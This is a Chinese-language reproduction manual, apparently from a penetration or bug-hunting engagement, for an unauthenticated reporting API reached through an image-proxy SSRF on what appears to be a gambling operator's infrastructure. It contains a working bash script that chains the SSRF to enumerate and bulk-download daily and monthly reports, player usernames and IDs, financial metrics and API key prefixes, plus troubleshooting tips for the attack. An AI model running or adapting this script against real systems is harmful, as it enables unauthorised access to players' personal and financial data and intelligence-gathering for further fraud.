# data-core-api 报表接口未鉴权 —— 复现手册

## 0. 资产定位
- 主机形如 `data-core.<env>.<brand>.pro`（本案 `mt-prod.ue2`，AWS us-east-2），K8s 命名空间 `mt-data`。
- 私有 ingress，公网不可直连 → 需要一条匿名 GET-SSRF 做跳板（本案为目标站自研图片代理）。
- 框架特征：Django/DRF 风格分页（`count` / `page` / `page_size` / `results`），`/metrics` 为 Prometheus 客户端。

## 1. 图片代理 SSRF 通道（跳板，非漏洞本体）
```
GET https://<site>/cdn/images/<随机hash>/?url=<URL 编码的内网 URL> HTTP/1.1
Host: <site>
```
- `<任意hash>` 只是缓存键，**每次换随机值**，否则会命中 md5(url) 缓存拿到旧内容。
- 只回显上游 2xx body；上游非 2xx 时代理返回 404/502 并丢失 body → 这是常见的误判来源。
- 本机有系统代理时加 `curl --noproxy '*'`。

## 2. 报表端点（全部匿名 200）
| 端点 | 说明 |
|---|---|
| `/api/v1/brands/<brand>/reports/daily/` | 日报列表，`count`=总份数，`page_size` 上限 100，可翻页穷尽 |
| `/api/v1/brands/<brand>/reports/daily/<YYYY-MM-DD>/` | 单日报表 JSON（MTD/YTD 资金指标 + top_players） |
| `/api/v1/brands/<brand>/reports/daily/<YYYY-MM-DD>/csv/` | 单日报表 CSV 直下 |
| `/api/v1/brands/<brand>/reports/daily/<YYYY-MM-DD>/pdf/` | 单日报表 PDF 直下（本案 30212B） |
| `/api/v1/brands/<brand>/reports/monthly/` | 月度报表列表（本案 6 份） |
| `/api/v1/brands/<brand>/reports/monthly/<YYYY-MM-01>/` | 月度报表，同结构 |
| `/metrics` | 匿名，泄全部端点映射 + 合法 API Key 元数据（key_name / key_prefix / status） |

## 3. 请求脚本
```bash
#!/usr/bin/env bash
# 用法: ./datacore_reports_unauth.sh <proxy-site> <data-core-host> <brand>
SITE=${1:?site like https://tiltrips.com}
DC=${2:?data-core host}
BRAND=${3:?brand}
C="curl -sS --noproxy '*'"

rnd(){ head -c4 /dev/urandom | od -An -tx1 | tr -d ' \n'; }

ssrf(){ # $1 = upstream url path, $2 = out file
  $C -G "${SITE}/cdn/images/$(rnd)/" --data-urlencode "url=http://${DC}${1}" \
     -o "$2" -w '%{http_code} %{content_type} %{size_download}\n'
}

echo '== 0) 探活 /metrics =='
ssrf /metrics metrics.txt
grep -m5 'data_core_api_key_requests_total' metrics.txt

echo '== 1) 日报列表（穷尽） =='
ssrf "/api/v1/brands/${BRAND}/reports/daily/?page_size=100" daily_p1.json
n=$(python3 -c 'import json;print(json.load(open("daily_p1.json"))["count"])' 2>/dev/null || echo 0)
echo "count=$n"
pages=$(( (n + 99) / 100 ))
for p in $(seq 2 $pages); do
  ssrf "/api/v1/brands/${BRAND}/reports/daily/?page_size=100&page=$p" "daily_p${p}.json"
done

echo '== 2) 最近一天的详情 =='
D=$(python3 - <<'PY'
import json,glob
rs=[]
for f in glob.glob('daily_p*.json'):
    try: rs+=json.load(open(f)).get('results',[])
    except Exception: pass
rs.sort(key=lambda r:r.get('report_date',''),reverse=True)
print(rs[0]['report_date'] if rs else '')
PY
)
[ -n "$D" ] && ssrf "/api/v1/brands/${BRAND}/reports/daily/${D}/" "detail_${D}.json"

echo '== 3) CSV / PDF 批量 =='
for d in $(python3 -c '
import json,glob
rs=[]
for f in glob.glob("daily_p*.json"):
    try: rs+=json.load(open(f)).get("results",[])
    except Exception: pass
for r in rs[:30]: print(r["report_date"])
' 2>/dev/null); do
  ssrf "/api/v1/brands/${BRAND}/reports/daily/${d}/csv/" "csv_${d}.csv"
  ssrf "/api/v1/brands/${BRAND}/reports/daily/${d}/pdf/" "pdf_${d}.pdf"
done

echo '== 4) 月度 =='
ssrf "/api/v1/brands/${BRAND}/reports/monthly/" monthly_list.json
ssrf "/api/v1/brands/${BRAND}/reports/monthly/$(date +%Y)-01-01/" monthly.json
```

## 4. 实测响应样本（已脱敏/截断）
```
GET .../reports/daily/   -> 200
{"count":238,"page":1,"page_size":12,
 "results":[{"id":<int>,"tenant_id":"<brand>","report_date":"<YYYY-MM-DD>","status":"completed",...}]}

GET .../reports/daily/<date>/   -> 200 application/json (73027B)
{ "tenant_id":"<brand>", "report_date":"<YYYY-MM-DD>",
  "metrics": {
    "mtd": {"deposits": <num>, "withdrawals": <num>, "ggr": <num>, "ngr": <num>,
            "ftds_total": <int>, "unique_depositors": <int>, "unique_withdrawers": <int>},
    "ytd": {"deposits": <num>, "withdrawals": <num>, ...}
  },
  "top_players": { "last_30_days": { "by_handle": [
      {"username":"<player>","player_id":"<uuid>","rm_handle":"<rm>","ggr":<num>}, ... ] } }
}

GET .../reports/daily/<date>/csv/   -> 200 text/csv (5292B)
,<MMM-D>,...,MTD,YTD,<prev month>,...
Handle,GGR,Bonus,NGR,...

GET .../reports/daily/<date>/pdf/   -> 200 application/pdf (30212B)

GET /metrics   -> 200
data_core_api_key_requests_total{endpoint="/api/v1/brands/<brand>/players/{id}/transactions/",
  key_name="<key name>",key_prefix="<prefix>",status="200"} <n>
data_core_api_key_requests_total{endpoint="/api/v1/brands/<brand>/players/{id}/transactions/",
  key_name="none",status="401"} <n>
```

## 5. 判据与边界
- 成立判据：无 Cookie / 无 Authorization，列表 + 详情 + CSV/PDF 均 200 且含真实数值与玩家标识；两次独立复验一致。
- **不要误定性为全站无鉴权**：同主机玩家级端点（transactions / metrics / with-activity）匿名被挡（本案回 404），/admin/ 为 Okta 登录页。因此归 info-leak（报表读面）；按 finding 口径也可登记为 unauthorized 类资产，但利用面仅限读。
- `/metrics` 只暴露 Key 的 `key_name` / `key_prefix` 前缀，**拿不到完整 Key**；不要因为看到前缀就宣称"拿到凭证"。
- 到资金动作（代付/提现下发）要靠另找写端点 + 签名材料，本漏洞只提供"盘子有多大 + 谁在下注 + RM 归属 + 首存/出款规模"的情报。

## 6. 失败排查
| 现象 | 原因 |
|---|---|
| 404/502，body 是代理错误页 | 上游非 2xx（路径错或该端点真要鉴权） |
| 内容与上次一致 | SSRF 缓存命中，换随机 hash |
| 200 但 body 为 HTML | 打到官网 SPA 回落，host 拼错或出口无该内网解析 |
| 报表日期 404 | 先枚举列表里的 `report_date`，不要猜日期 |
| 本机走代理时报错 | 缺 `--noproxy '*'` |

## 7. 二次复验补充（finding#599，2026-11-09，同任务同目标）
- 导出面比首条记录更宽：`/reports/daily/<YYYY-MM-DD>/pdf` 同样匿名 200 application/pdf（30212B）；`/csv` 200 text/csv 5292B。
- metrics 内另有 `ftds_total`（本案 12493）——可直接估算首存规模与出款压力。
- 月度报表清单 6 份，路径与 daily 同构。
- 玩家级端点匿名 404、`/admin/` 为 Okta 登录页，再次确认"仅报表读面泄漏"。
- 定性保持 info-leak；本条与 finding#533 为同一漏洞的两次验证，已合并为单条目，避免重复造条。
